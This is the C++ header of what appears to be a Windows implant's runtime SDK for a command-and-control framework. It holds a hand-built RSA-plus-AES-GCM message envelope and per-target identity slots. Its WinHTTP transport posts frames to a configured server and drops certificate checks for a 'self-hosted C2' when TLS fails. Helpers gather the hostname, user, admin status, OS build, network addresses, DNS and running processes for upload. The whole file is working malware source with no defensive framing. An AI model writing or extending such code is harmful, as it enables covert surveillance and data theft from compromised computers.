#pragma once
// ─────────────────────────────────────────────────────────────────────────
// agent_runtime.h — fixed v2 payload runtime SDK (Windows, MinGW-w64)
//
// Framework-owned responsibilities:
//   * v2 protocol envelope (version, key_id, RSA-2048 + AES-256-GCM,
//     payload_id/session/seq/msg_type inner header, per-session monotonic seq)
//   * HTTP(S) transport (WinHTTP, self-signed cert bypass for self-hosted C2)
//   * pending event/artifact buffers and safe file/screen helpers
//
// Generated agent code and user C++ modules only produce Records/Artifacts
// or call the safe helpers below. They never implement crypto or framing.
// ─────────────────────────────────────────────────────────────────────────

#ifndef _WIN32
#error "agent_runtime.h only supports Windows builds (MinGW-w64)"
#endif

#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <windows.h>
#include <winhttp.h>
#include <bcrypt.h>
#include <objidl.h>
#include <gdiplus.h>
#include <tlhelp32.h>
#include <iphlpapi.h>
#include <lmcons.h>
#include <shellapi.h>
#include <vector>
#include <array>
#include <initializer_list>
#include <cwchar>
#include <string>
#include <utility>
#include <algorithm>
#include <cstdint>
#include <cstring>
#include <cstdio>
#include <ctime>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "gdiplus.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")

namespace agentrt {

struct Config {
    std::string key_id;
    std::string pub_n_hex;
    std::string pub_e_hex;
    std::string server_host;
    int server_port = 443;
    std::string method;
    std::string path;
    std::string content_type;
    std::string user_agent;
    std::vector<std::pair<std::string, std::string>> headers;
};
extern Config g_cfg;

// ── build-time identity slot (patched per target; volatile prevents folding) ──
inline std::string slot_value(const char* slot) {
    const volatile char* p = slot;
    std::string out;
    while (*p) {
        out.push_back(*p);
        ++p;
    }
    return out;
}

// ── execution timeout guard ────────────────────────────────────────────
inline ULONGLONG g_deadline_ms = 0;

inline void set_timeout_seconds(int sec) {
    g_deadline_ms = sec > 0 ? GetTickCount64() + (ULONGLONG)sec * 1000ULL : 0;
}

inline bool timed_out() {
    return g_deadline_ms != 0 && GetTickCount64() >= g_deadline_ms;
}

// ── small encoding helpers ──────────────────────────────────────────────
inline std::string wide_to_utf8(const std::wstring& w) {
    if (w.empty()) return std::string();
    int n = WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), NULL, 0, NULL, NULL);
    if (n <= 0) return std::string();
    std::string out((size_t)n, '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), &out[0], n, NULL, NULL);
    return out;
}

inline std::wstring utf8_to_wide(const std::string& s) {
    if (s.empty()) return std::wstring();
    int n = MultiByteToWideChar(CP_UTF8, 0, s.data(), (int)s.size(), NULL, 0);
    if (n <= 0) return std::wstring();
    std::wstring out((size_t)n, L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.data(), (int)s.size(), &out[0], n);
    return out;
}

inline std::string json_quote(const std::string& s) {
    std::string out;
    out.reserve(s.size() + 2);
    out.push_back('"');
    for (unsigned char c : s) {
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\b': out += "\\b"; break;
            case '\f': out += "\\f"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (c < 0x20) {
                    char buf[8];
                    sprintf(buf, "\\u%04x", (unsigned)c);
                    out += buf;
                } else {
                    out.push_back((char)c);
                }
        }
    }
    out.push_back('"');
    return out;
}

inline std::string url_encode(const std::string& s) {
    static const char* hex = "0123456789ABCDEF";
    std::string out;
    for (unsigned char c : s) {
        if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
            c == '-' || c == '_' || c == '.' || c == '~') {
            out.push_back((char)c);
        } else if (c == ' ') {
            out.push_back('+');
        } else {
            out.push_back('%');
            out.push_back(hex[c >> 4]);
            out.push_back(hex[c & 0x0F]);
        }
    }
    return out;
}

inline std::string now_iso() {
    time_t now = time(NULL);
    struct tm tmv;
    gmtime_s(&tmv, &now);
    char buf[32];
    strftime(buf, sizeof(buf), "%Y-%m-%dT%H:%M:%SZ", &tmv);
    return std::string(buf);
}

// ── random / hex ────────────────────────────────────────────────────────
inline bool rand_bytes(void* buf, unsigned long len) {
    if (!buf || len == 0) return true;
    return BCryptGenRandom(NULL, (PUCHAR)buf, len, BCRYPT_USE_SYSTEM_PREFERRED_RNG) >= 0;
}

inline std::string random_hex(size_t bytes) {
    std::string out;
    out.reserve(bytes * 2);
    static const char* digits = "0123456789abcdef";
    std::vector<unsigned char> buf(bytes);
    if (bytes > 0 && !rand_bytes(buf.data(), (unsigned long)bytes)) buf.assign(bytes, 0);
    for (size_t i = 0; i < bytes; ++i) {
        out.push_back(digits[buf[i] >> 4]);
        out.push_back(digits[buf[i] & 0x0F]);
    }
    return out;
}

inline int hex_nibble(char c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

inline bool hex_decode(const std::string& in, std::vector<uint8_t>& out) {
    if (in.size() % 2 != 0) return false;
    out.clear();
    out.reserve(in.size() / 2);
    for (size_t i = 0; i < in.size(); i += 2) {
        int hi = hex_nibble(in[i]), lo = hex_nibble(in[i + 1]);
        if (hi < 0 || lo < 0) return false;
        out.push_back((uint8_t)((hi << 4) | lo));
    }
    return true;
}

// ── RSA-2048 PKCS#1 v1.5 (public key wrap only) ─────────────────────────
typedef std::array<uint32_t, 64> Bi2048;

inline void bi_mul(const Bi2048& a, const Bi2048& b, uint32_t out[128]) {
    memset(out, 0, 128 * sizeof(uint32_t));
    for (int i = 0; i < 64; i++) {
        if (!a[i]) continue;
        uint64_t carry = 0;
        for (int j = 0; j < 64; j++) {
            uint64_t cur = (uint64_t)out[i + j] + (uint64_t)a[i] * b[j] + carry;
            out[i + j] = (uint32_t)cur;
            carry = cur >> 32;
        }
        int k = i + 64;
        while (carry && k < 128) {
            uint64_t cur = (uint64_t)out[k] + carry;
            out[k] = (uint32_t)cur;
            carry = cur >> 32;
            k++;
        }
    }
}

inline int bi_cmp(const uint32_t a[65], const uint32_t b[64]) {
    if (a[64]) return 1;
    for (int i = 63; i >= 0; i--) {
        if (a[i] > b[i]) return 1;
        if (a[i] < b[i]) return -1;
    }
    return 0;
}

inline void bi_sub(uint32_t a[65], const uint32_t b[64]) {
    uint32_t borrow = 0;
    for (int i = 0; i < 64; i++) {
        uint64_t ai = a[i];
        uint64_t d = ai - b[i] - borrow;
        a[i] = (uint32_t)d;
        borrow = (ai < (uint64_t)b[i] + borrow) ? 1 : 0;
    }
    if (borrow && a[64]) a[64]--;
}

inline void bi_mod(const uint32_t in[128], const Bi2048& n, Bi2048& out) {
    int topN = 63;
    while (topN >= 0 && n[topN] == 0) topN--;
    if (topN < 0) { out.fill(0); return; }
    int nBits = 0;
    { uint32_t v = n[topN]; while (v) { nBits++; v >>= 1; } }
    nBits += 32 * topN;

    int topT = 127;
    while (topT >= 0 && in[topT] == 0) topT--;
    if (topT < 0) { out.fill(0); return; }
    int tBits = 0;
    { uint32_t v = in[topT]; while (v) { tBits++; v >>= 1; } }
    tBits += 32 * topT;

    uint32_t R[65] = {0};
    for (int b = tBits - 1; b >= 0; b--) {
        uint32_t carry = 0;
        for (int i = 0; i < 65; i++) {
            uint64_t r = ((uint64_t)R[i] << 1) | carry;
            R[i] = (uint32_t)(r & 0xFFFFFFFFu);
            carry = (uint32_t)(r >> 32);
        }
        int word = b >> 5, bit = b & 31;
        R[0] |= (uint32_t)((in[word] >> bit) & 1);
        if (bi_cmp(R, n.data()) >= 0) bi_sub(R, n.data());
    }
    memcpy(out.data(), R, 64 * sizeof(uint32_t));
}

inline void bi_powmod_small_e(const Bi2048& base, uint32_t e, const Bi2048& n, Bi2048& out) {
    Bi2048 result;
    result.fill(0);
    result[0] = 1;
    Bi2048 cur = base;
    while (e) {
        if (e & 1) {
            uint32_t prod[128];
            bi_mul(result, cur, prod);
            bi_mod(prod, n, result);
        }
        e >>= 1;
        if (e) {
            uint32_t prod[128];
            bi_mul(cur, cur, prod);
            bi_mod(prod, n, cur);
        }
    }
    out = result;
}

inline bool pkcs1_v1_5_pad(const uint8_t* msg, size_t msg_len, uint8_t out[256]) {
    if (msg_len > 256 - 11) return false;
    out[0] = 0x00;
    out[1] = 0x02;
    size_t ps_len = 256 - 3 - msg_len;
    for (size_t i = 0; i < ps_len; i++) {
        uint8_t b = 0;
        if (!rand_bytes(&b, 1)) return false;
        if (b == 0) { --i; continue; }
        out[2 + i] = b;
    }
    out[2 + ps_len] = 0x00;
    memcpy(out + 3 + ps_len, msg, msg_len);
    return true;
}

inline bool rsa_wrap_session_key(const uint8_t session_key[32], uint8_t rsa_ct[256]) {
    std::vector<uint8_t> nBytes, eBytes;
    if (!hex_decode(g_cfg.pub_n_hex, nBytes) || nBytes.size() != 256) return false;
    if (!hex_decode(g_cfg.pub_e_hex, eBytes) || eBytes.empty() || eBytes.size() > 4) return false;
    uint8_t padded[256];
    if (!pkcs1_v1_5_pad(session_key, 32, padded)) return false;
    Bi2048 m, n;
    for (int i = 0; i < 64; i++) {
        uint32_t w = ((uint32_t)padded[i * 4] << 24) | ((uint32_t)padded[i * 4 + 1] << 16) |
                     ((uint32_t)padded[i * 4 + 2] << 8) | (uint32_t)padded[i * 4 + 3];
        m[63 - i] = w;
        w = ((uint32_t)nBytes[i * 4] << 24) | ((uint32_t)nBytes[i * 4 + 1] << 16) |
            ((uint32_t)nBytes[i * 4 + 2] << 8) | (uint32_t)nBytes[i * 4 + 3];
        n[63 - i] = w;
    }
    uint32_t e = 0;
    for (size_t i = 0; i < eBytes.size(); i++) e = (e << 8) | eBytes[i];
    Bi2048 c;
    bi_powmod_small_e(m, e, n, c);
    for (int i = 0; i < 64; i++) {
        uint32_t w = c[63 - i];
        rsa_ct[i * 4] = (uint8_t)(w >> 24);
        rsa_ct[i * 4 + 1] = (uint8_t)(w >> 16);
        rsa_ct[i * 4 + 2] = (uint8_t)(w >> 8);
        rsa_ct[i * 4 + 3] = (uint8_t)w;
    }
    return true;
}

// ── AES-256-GCM via BCrypt ──────────────────────────────────────────────
inline bool aes_gcm_encrypt(const uint8_t key[32], const uint8_t* plaintext, size_t len,
                            const uint8_t* aad, size_t aad_len, std::vector<uint8_t>& out) {
    BCRYPT_ALG_HANDLE hAlg = NULL;
    if (BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0) < 0) return false;
    if (BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                          (ULONG)sizeof(BCRYPT_CHAIN_MODE_GCM), 0) < 0) {
        BCryptCloseAlgorithmProvider(hAlg, 0);
        return false;
    }
    BCRYPT_KEY_HANDLE hKey = NULL;
    if (BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0, (PUCHAR)key, 32, 0) < 0) {
        BCryptCloseAlgorithmProvider(hAlg, 0);
        return false;
    }
    uint8_t nonce[12], tag[16];
    if (!rand_bytes(nonce, sizeof(nonce)) || !rand_bytes(tag, sizeof(tag))) {
        BCryptDestroyKey(hKey);
        BCryptCloseAlgorithmProvider(hAlg, 0);
        return false;
    }
    memset(tag, 0, sizeof(tag));
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO ai;
    ZeroMemory(&ai, sizeof(ai));
    ai.cbSize = sizeof(ai);
    ai.dwInfoVersion = BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO_VERSION;
    ai.pbNonce = nonce;
    ai.cbNonce = sizeof(nonce);
    ai.pbTag = tag;
    ai.cbTag = sizeof(tag);
    uint8_t zeroAad = 0;
    ai.pbAuthData = aad ? (PUCHAR)aad : &zeroAad;
    ai.cbAuthData = (ULONG)aad_len;
    std::vector<uint8_t> ct(len);
    ULONG cbCipher = 0;
    NTSTATUS st = BCryptEncrypt(hKey, (PUCHAR)plaintext, (ULONG)len, &ai, NULL, 0,
                                ct.empty() ? NULL : ct.data(), (ULONG)ct.size(), &cbCipher, 0);
    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);
    if (st < 0) return false;
    out.resize(sizeof(nonce) + cbCipher + sizeof(tag));
    memcpy(out.data(), nonce, sizeof(nonce));
    if (cbCipher > 0) memcpy(out.data() + sizeof(nonce), ct.data(), cbCipher);
    memcpy(out.data() + sizeof(nonce) + cbCipher, tag, sizeof(tag));
    return true;
}




// Encrypts plaintext into the v2 envelope body:
// rsa_ct(256) | gcm_nonce(12) | plain_len(4 BE AAD) | gcm_ct | tag(16) | pad(4KB)
inline bool encrypt_envelope_body(const std::string& plaintext, std::string& out) {
    out.clear();
    uint8_t session_key[32];
    if (!rand_bytes(session_key, sizeof(session_key))) { return false; }
    uint8_t rsa_ct[256];
    if (!rsa_wrap_session_key(session_key, rsa_ct)) { return false; }
    uint32_t plain_len = (uint32_t)plaintext.size();
    uint8_t len_bytes[4] = {
        (uint8_t)((plain_len >> 24) & 0xFF), (uint8_t)((plain_len >> 16) & 0xFF),
        (uint8_t)((plain_len >> 8) & 0xFF), (uint8_t)(plain_len & 0xFF)};
    std::vector<uint8_t> gcm;
    if (!aes_gcm_encrypt(session_key, (const uint8_t*)plaintext.data(), plaintext.size(),
                         len_bytes, sizeof(len_bytes), gcm)) { return false; }
    if (gcm.size() < 12 + 16) return false;
    out.reserve(4096);
    out.append((const char*)rsa_ct, sizeof(rsa_ct));
    out.append((const char*)gcm.data(), 12);
    out.append((const char*)len_bytes, sizeof(len_bytes));
    out.append((const char*)gcm.data() + 12, gcm.size() - 12);
    size_t bodyLen = out.size();
    size_t padded = ((bodyLen + 4095) / 4096) * 4096;
    out.resize(padded, '\0');
    if (padded > bodyLen) rand_bytes(&out[bodyLen], (unsigned long)(padded - bodyLen));
    return true;
}


// ── v2 framing / per-process session ────────────────────────────────────
inline bool g_session_init = false;
inline uint8_t g_session_id[8];
inline uint64_t g_frame_seq = 0;

inline void seq_init() {
    if (g_session_init) return;
    if (!rand_bytes(g_session_id, sizeof(g_session_id))) memset(g_session_id, 0, sizeof(g_session_id));
    g_frame_seq = 0;
    g_session_init = true;
}

inline std::string session_id_hex() {
    seq_init();
    static const char* digits = "0123456789abcdef";
    std::string out;
    out.reserve(16);
    for (int i = 0; i < 8; ++i) {
        out.push_back(digits[g_session_id[i] >> 4]);
        out.push_back(digits[g_session_id[i] & 0x0F]);
    }
    return out;
}

inline void append_u32_be(std::string& s, uint32_t v) {
    s.push_back((char)((v >> 24) & 0xFF));
    s.push_back((char)((v >> 16) & 0xFF));
    s.push_back((char)((v >> 8) & 0xFF));
    s.push_back((char)(v & 0xFF));
}
inline void append_u16_be(std::string& s, uint16_t v) {
    s.push_back((char)((v >> 8) & 0xFF));
    s.push_back((char)(v & 0xFF));
}

// Builds the fixed inner header + business body and returns the outer wire
// frame: 0x03 | ver(1) | keyIdLen(1) | keyId | connNonce(16) | envelope.
inline bool build_wire_frame(const std::string& payload_id_hex, uint8_t msg_type,
                             const std::string& body, std::string& out) {
    std::vector<uint8_t> pid;
    if (!hex_decode(payload_id_hex, pid) || pid.size() != 16) { return false; }
    seq_init();
    uint64_t seq = ++g_frame_seq;
    std::string inner;
    inner.reserve(1 + 16 + 8 + 8 + 1 + 1 + 4 + body.size());
    inner.push_back((char)1); // inner version
    inner.append((const char*)pid.data(), 16);
    inner.append((const char*)g_session_id, 8);
    for (int i = 0; i < 8; ++i) inner.push_back((char)((seq >> (8 * (7 - i))) & 0xFF));
    inner.push_back((char)msg_type);
    inner.push_back((char)0); // flags
    append_u32_be(inner, (uint32_t)body.size());
    inner += body;

    std::string env;
    if (!encrypt_envelope_body(inner, env)) { return false; }
    uint8_t conn_nonce[16];
    if (!rand_bytes(conn_nonce, sizeof(conn_nonce))) return false;
    out.clear();
    out.reserve(3 + g_cfg.key_id.size() + 16 + env.size());
    out.push_back((char)0x03);
    out.push_back((char)1);
    out.push_back((char)g_cfg.key_id.size());
    out += g_cfg.key_id;
    out.append((const char*)conn_nonce, sizeof(conn_nonce));
    out += env;
    return true;
}

inline bool http_post(const std::string& body) {
    std::wstring host = utf8_to_wide(g_cfg.server_host);
    std::wstring method = utf8_to_wide(g_cfg.method.empty() ? "POST" : g_cfg.method);
    std::wstring path = utf8_to_wide(g_cfg.path.empty() ? "/" : g_cfg.path);
    std::wstring ua = utf8_to_wide(g_cfg.user_agent.empty() ? "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" : g_cfg.user_agent);
    HINTERNET session = WinHttpOpen(ua.c_str(), WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                    WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) { return false; }
    WinHttpSetTimeouts(session, 10000, 10000, 10000, 20000);
    HINTERNET conn = WinHttpConnect(session, host.c_str(), (INTERNET_PORT)g_cfg.server_port, 0);
    if (!conn) { WinHttpCloseHandle(session); return false; }
    HINTERNET req = WinHttpOpenRequest(conn, method.c_str(), path.c_str(), NULL,
                                       WINHTTP_DEFAULT_ACCEPT_TYPES, NULL, WINHTTP_FLAG_SECURE);
    if (!req) { WinHttpCloseHandle(conn); WinHttpCloseHandle(session); return false; }
    std::wstring headers;
    if (!g_cfg.content_type.empty()) headers += utf8_to_wide("Content-Type: " + g_cfg.content_type + "\r\n");
    for (size_t i = 0; i < g_cfg.headers.size(); ++i) {
        headers += utf8_to_wide(g_cfg.headers[i].first + ": " + g_cfg.headers[i].second + "\r\n");
    }
    BOOL ok = WinHttpSendRequest(req, headers.empty() ? WINHTTP_NO_ADDITIONAL_HEADERS : headers.c_str(),
                                 headers.empty() ? 0 : (DWORD)-1L, (LPVOID)body.data(),
                                 (DWORD)body.size(), (DWORD)body.size(), 0);
    if (!ok && GetLastError() == ERROR_WINHTTP_SECURE_FAILURE) {
        DWORD flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                      SECURITY_FLAG_IGNORE_CERT_DATE_INVALID;
        if (WinHttpSetOption(req, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags))) {
            ok = WinHttpSendRequest(req, headers.empty() ? WINHTTP_NO_ADDITIONAL_HEADERS : headers.c_str(),
                                    headers.empty() ? 0 : (DWORD)-1L, (LPVOID)body.data(),
                                    (DWORD)body.size(), (DWORD)body.size(), 0);
        }
    }
    if (ok) ok = WinHttpReceiveResponse(req, NULL);
    if (ok) {
        DWORD status = 0, slen = sizeof(status);
        if (!WinHttpQueryHeaders(req, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                 WINHTTP_HEADER_NAME_BY_INDEX, &status, &slen, WINHTTP_NO_HEADER_INDEX) ||
            status < 200 || status >= 300) {
            ok = FALSE;
        }
    }
    WinHttpCloseHandle(req);
    WinHttpCloseHandle(conn);
    WinHttpCloseHandle(session);
    return ok == TRUE;
}

inline bool send_frame(uint8_t msg_type, const std::string& payload_id_hex, const std::string& body) {
    if (timed_out()) return false;
    std::string frame;
    if (!build_wire_frame(payload_id_hex, msg_type, body, frame)) return false;
    return http_post(frame);
}

// ── structured records / artifacts ──────────────────────────────────────
struct Field {
    std::string key;
    std::string raw;
    std::string json;
};

inline Field str_field(const std::string& key, const std::string& value) {
    Field f; f.key = key; f.raw = value; f.json = json_quote(value); return f;
}
inline Field int_field(const std::string& key, long long value) {
    Field f; f.key = key; f.raw = std::to_string(value); f.json = f.raw; return f;
}
inline Field bool_field(const std::string& key, bool value) {
    Field f; f.key = key; f.raw = value ? "true" : "false"; f.json = f.raw; return f;
}
inline Field json_field(const std::string& key, const std::string& json_literal) {
    Field f; f.key = key; f.raw = json_literal; f.json = json_literal; return f;
}

struct Record {
    std::string module;
    std::string type;
    std::vector<Field> fields;
};

struct Artifact {
    std::string category;
    std::string name;
    std::vector<uint8_t> data;
};

struct Sink {
    std::vector<Record> records;
    std::vector<Artifact> artifacts;
    void emit(const Record& r) { records.push_back(r); }
    void attach(const std::string& category, const std::string& name, const std::vector<uint8_t>& data) {
        Artifact a; a.category = category; a.name = name; a.data = data; artifacts.push_back(a);
    }
};

inline bool want(const std::vector<std::string>& fields, const std::string& key) {
    if (fields.empty()) return true;
    for (const auto& f : fields) if (f == key) return true;
    return false;
}

struct Params {
    std::vector<std::pair<std::string, std::string>> items;
    Params() {}
    Params(std::initializer_list<std::pair<std::string, std::string>> init) : items(init) {}
    std::string str(const std::string& key, const std::string& def = "") const {
        for (const auto& it : items) if (it.first == key) return it.second;
        return def;
    }
    bool has(const std::string& key) const {
        for (const auto& it : items) if (it.first == key) return true;
        return false;
    }
    long long intval(const std::string& key, long long def = 0) const {
        std::string s = str(key, "");
        if (s.empty()) return def;
        return atoll(s.c_str());
    }
    bool boolval(const std::string& key, bool def = false) const {
        std::string s = str(key, "");
        if (s.empty()) return def;
        return s == "true" || s == "1";
    }
    std::vector<std::string> list(const std::string& key) const {
        std::vector<std::string> out;
        std::string s = str(key, "");
        size_t start = 0;
        while (start <= s.size()) {
            size_t pos = s.find('\x1f', start);
            if (pos == std::string::npos) { out.push_back(s.substr(start)); break; }
            out.push_back(s.substr(start, pos - start));
            start = pos + 1;
        }
        return out;
    }
};

inline std::string join_list(const std::vector<std::string>& v) {
    std::string out;
    for (size_t i = 0; i < v.size(); ++i) {
        if (i) out.push_back('\x1f');
        out += v[i];
    }
    return out;
}

inline std::string find_field_json(const std::vector<Record>& records, const std::string& instance,
                                   const std::string& key, const Record* current = nullptr) {
    if (current) {
        if (current->module == instance) {
            for (const auto& f : current->fields) if (f.key == key) return f.json;
        }
    }
    for (const auto& r : records) {
        if (r.module != instance) continue;
        for (const auto& f : r.fields) if (f.key == key) return f.json;
    }
    return "null";
}

inline std::string find_field_raw(const std::vector<Record>& records, const std::string& instance,
                                  const std::string& key, const Record* current = nullptr) {
    if (current) {
        if (current->module == instance) {
            for (const auto& f : current->fields) if (f.key == key) return f.raw;
        }
    }
    for (const auto& r : records) {
        if (r.module != instance) continue;
        for (const auto& f : r.fields) if (f.key == key) return f.raw;
    }
    return "";
}

inline std::string records_json(const std::vector<Record>& records, const Record* only = nullptr) {
    std::string out = "[";
    bool firstRec = true;
    auto emit_rec = [&](const Record& r) {
        if (!firstRec) out += ",";
        firstRec = false;
        out += "{\"module\":" + json_quote(r.module) + ",\"type\":" + json_quote(r.type) + ",\"fields\":{";
        for (size_t i = 0; i < r.fields.size(); ++i) {
            if (i) out += ",";
            out += json_quote(r.fields[i].key) + ":" + r.fields[i].json;
        }
        out += "}}";
    };
    if (only) emit_rec(*only);
    else for (const auto& r : records) emit_rec(r);
    out += "]";
    return out;
}

inline std::string artifact_frame_body(const Artifact& a) {
    std::string body;
    std::string cat = a.category.size() > 65535 ? a.category.substr(0, 65535) : a.category;
    std::string name = a.name.size() > 65535 ? a.name.substr(0, 65535) : a.name;
    append_u16_be(body, (uint16_t)cat.size());
    body += cat;
    append_u16_be(body, (uint16_t)name.size());
    body += name;
    body.append((const char*)a.data.data(), a.data.size());
    return body;
}

// ── Win32 collection helpers ────────────────────────────────────────────
inline std::string get_hostname() {
    wchar_t buf[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = MAX_COMPUTERNAME_LENGTH + 1;
    if (GetComputerNameW(buf, &size)) return wide_to_utf8(std::wstring(buf, size));
    return "Unknown";
}

inline std::string get_username() {
    wchar_t buf[UNLEN + 1];
    DWORD size = UNLEN + 1;
    if (GetUserNameW(buf, &size)) return wide_to_utf8(std::wstring(buf, size > 0 ? size - 1 : 0));
    return "Unknown";
}

inline std::string get_domain() {
    wchar_t buf[256];
    DWORD size = 256;
    if (GetEnvironmentVariableW(L"USERDOMAIN", buf, size) > 0) return wide_to_utf8(buf);
    return "";
}

inline std::string get_arch() {
    return sizeof(void*) == 8 ? "x64" : "x86";
}

inline bool is_admin() {
    BOOL admin = FALSE;
    SID_IDENTIFIER_AUTHORITY nt = SECURITY_NT_AUTHORITY;
    PSID group = NULL;
    if (AllocateAndInitializeSid(&nt, 2, SECURITY_BUILTIN_DOMAIN_RID, DOMAIN_ALIAS_RID_ADMINS,
                                 0, 0, 0, 0, 0, 0, &group)) {
        CheckTokenMembership(NULL, group, &admin);
        FreeSid(group);
    }
    return admin != FALSE;
}

struct OSInfo {
    std::string version;
    int major = 0, minor = 0, build = 0;
};

inline OSInfo get_os_info() {
    OSInfo info;
    typedef LONG(WINAPI* RtlGetVersionFn)(PRTL_OSVERSIONINFOW);
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (ntdll) {
        RtlGetVersionFn fn = (RtlGetVersionFn)GetProcAddress(ntdll, "RtlGetVersion");
        if (fn) {
            RTL_OSVERSIONINFOW v;
            ZeroMemory(&v, sizeof(v));
            v.dwOSVersionInfoSize = sizeof(v);
            if (fn(&v) == 0) {
                info.major = (int)v.dwMajorVersion;
                info.minor = (int)v.dwMinorVersion;
                info.build = (int)v.dwBuildNumber;
                char buf[96];
                sprintf(buf, "Windows %d.%d Build %d", info.major, info.minor, info.build);
                info.version = buf;
                return info;
            }
        }
    }
    info.version = "Windows";
    return info;
}

inline std::string get_os_version() { return get_os_info().version; }
inline long long get_os_major() { return get_os_info().major; }
inline long long get_os_minor() { return get_os_info().minor; }
inline long long get_os_build() { return get_os_info().build; }

inline long long get_uptime_seconds() {
    ULONGLONG ms = GetTickCount64();
    return (long long)(ms / 1000ULL);
}

struct NetInfo {
    std::string macs;
    std::string ips;
    std::string gateway;
    std::string dns;
};

inline std::string join_unique(std::vector<std::string> vals, const std::string& sep) {
    std::string out;
    for (size_t i = 0; i < vals.size(); ++i) {
        bool dup = false;
        for (size_t j = 0; j < i; ++j) if (vals[j] == vals[i]) { dup = true; break; }
        if (dup || vals[i].empty()) continue;
        if (!out.empty()) out += sep;
        out += vals[i];
    }
    return out;
}

inline NetInfo get_net_info() {
    NetInfo ni;
    std::vector<std::string> macs, ips, gws;
    ULONG len = 15000;
    PIP_ADAPTER_INFO buf = (PIP_ADAPTER_INFO)malloc(len);
    if (buf) {
        if (GetAdaptersInfo(buf, &len) == ERROR_BUFFER_OVERFLOW) {
            free(buf);
            buf = (PIP_ADAPTER_INFO)malloc(len);
        }
        if (buf && GetAdaptersInfo(buf, &len) == ERROR_SUCCESS) {
            for (PIP_ADAPTER_INFO p = buf; p; p = p->Next) {
                char mac[32];
                sprintf(mac, "%02X:%02X:%02X:%02X:%02X:%02X",
                        p->Address[0], p->Address[1], p->Address[2], p->Address[3], p->Address[4], p->Address[5]);
                macs.push_back(mac);
                for (IP_ADDR_STRING* ip = &p->IpAddressList; ip; ip = ip->Next) {
                    std::string s = ip->IpAddress.String;
                    if (!s.empty() && s != "0.0.0.0" && s != "127.0.0.1") ips.push_back(s);
                }
                for (IP_ADDR_STRING* gw = &p->GatewayList; gw; gw = gw->Next) {
                    std::string s = gw->IpAddress.String;
                    if (!s.empty() && s != "0.0.0.0") gws.push_back(s);
                }
            }
        }
        free(buf);
    }
    ni.macs = join_unique(macs, ", ");
    ni.ips = join_unique(ips, ", ");
    ni.gateway = join_unique(gws, ", ");
    FIXED_INFO* fi = (FIXED_INFO*)malloc(sizeof(FIXED_INFO));
    ULONG fiLen = sizeof(FIXED_INFO);
    if (fi) {
        if (GetNetworkParams(fi, &fiLen) == ERROR_BUFFER_OVERFLOW) {
            free(fi);
            fi = (FIXED_INFO*)malloc(fiLen);
        }
        if (fi && GetNetworkParams(fi, &fiLen) == ERROR_SUCCESS) {
            std::vector<std::string> dns;
            for (IP_ADDR_STRING* d = &fi->DnsServerList; d; d = d->Next) {
                std::string s = d->IpAddress.String;
                if (!s.empty()) dns.push_back(s);
            }
            ni.dns = join_unique(dns, ", ");
        }
        free(fi);
    }
    return ni;
}

inline std::string get_mac_addresses() { return get_net_info().macs; }
inline std::string get_internal_ips() { return get_net_info().ips; }
inline std::string get_gateway() { return get_net_info().gateway; }
inline std::string get_dns_servers() { return get_net_info().dns; }

struct ProcessInfo {
    std::string name;
    std::string path;
    long long pid;
};

inline std::vector<ProcessInfo> list_processes(int limit, bool include_path) {
    std::vector<ProcessInfo> out;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return out;
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if ((int)out.size() >= limit) break;
            ProcessInfo pi;
            pi.name = wide_to_utf8(pe.szExeFile);
            pi.pid = pe.th32ProcessID;
            if (include_path) {
                HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pe.th32ProcessID);
                if (h) {
                    wchar_t path[MAX_PATH * 2];
                    DWORD sz = MAX_PATH * 2;
                    if (QueryFullProcessImageNameW(h, 0, path, &sz)) pi.path = wide_to_utf8(std::wstring(path, sz));
                    CloseHandle(h);
                }
            }
            out.push_back(pi);
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return out;
}

inline bool has_desktop() {
    return GetSystemMetrics(SM_CXSCREEN) > 0 && GetProcessWindowStation() != NULL;
}

inline void wait_ms(int ms) {
    if (ms <= 0) return;
    if (g_deadline_ms != 0) {
        ULONGLONG now = GetTickCount64();
        if (now >= g_deadline_ms) return;
        ULONGLONG remaining = g_deadline_ms - now;
        if (remaining < (ULONGLONG)ms) ms = (int)remaining;
    }
    Sleep((DWORD)ms);
}

